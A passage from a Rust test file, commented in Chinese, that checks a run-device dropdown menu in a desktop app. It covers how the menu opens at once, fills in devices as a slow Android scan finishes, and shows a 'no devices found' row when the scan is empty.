    let rows = &app.popup().expect("菜单开着").levels[0].rows;
    (rows.iter())
        .map(|row| match row {
            PopupRow::Item { label, enabled, .. } => Some((label.title.clone(), *enabled)),
            _ => None,
        })
        .collect()
}

/// 选设备是下拉按钮（设备名加箭头），按下立即打开菜单：已经列出的设备先显示，最后一行是不能选的
/// 「正在查找设备」；慢的来源列好后打开着的菜单补上它的设备，列完时去掉「正在查找」。
#[test]
#[cfg(unix)]
fn the_device_menu_opens_at_once_and_fills_in() {
    let (mut app, dir, _log) = app_project("run-device-scan");
    paint(&mut app);
    let hit = HeaderHit::Run(RunButton::Device);
    let rect = app.hits.terminal.iter().find(|(_, h)| *h == hit).unwrap().0;
    assert!(rect.w > 60.0, "设备按钮显示设备名：{rect:?}");
    // 重新列时 Android 来源很慢：先不返回，期间插上了一台新手机。
    app.run.test_held = vec![Source::Android];
    app.run
        .test_devices
        .push(device("R58M", Platform::Android, DeviceKind::Phone));
    let device = run_button(&mut app, RunButton::Device).unwrap();
    click(&mut app, device);
    assert_eq!(app.overlays.menu_button, Some(MenuButton::RunDevices));
    assert!(app.run.scanning);
    let loading = Some((
        winc_i18n::t!("terminal-run-devices-loading").to_owned(),
        false,
    ));
    let items = popup_items(&app);
    assert_eq!(items.last(), Some(&loading));
    assert!(
        items.contains(&Some(("f1c527a1 name".to_owned(), true))),
        "之前列出的还在"
    );
    assert!(!items.contains(&Some(("R58M name".to_owned(), true))));

    app.release_test_source(Source::Android);
    assert!(!app.run.scanning);
    let items = popup_items(&app);
    assert!(
        items.contains(&Some(("R58M name".to_owned(), true))),
        "{items:?}"
    );
    assert!(!items.contains(&loading), "列完了：{items:?}");
    // 补上以后选的是新的一行对应的设备。
    let index = app.run.devices.iter().position(|d| d.id == "R58M").unwrap();
    app.select_run_device(index);
    assert_eq!(app.run.device().unwrap().id, "R58M");
    clean(&dir);
}

/// 一台设备也没有列到时设备按钮显示「选择设备」，菜单中只有一行不能选的「没有找到设备」。
#[test]
#[cfg(unix)]
fn no_devices_says_so() {
    let (mut app, dir, _log) = app_project("run-no-devices");
    app.run.test_devices.clear();
    app.scan_devices();
    let device = run_button(&mut app, RunButton::Device).unwrap();
    click(&mut app, device);
    let none = Some((winc_i18n::t!("terminal-run-no-devices").to_owned(), false));
    assert_eq!(popup_items(&app), vec![none]);
    assert!(app.run.device().is_none());
    clean(&dir);
}
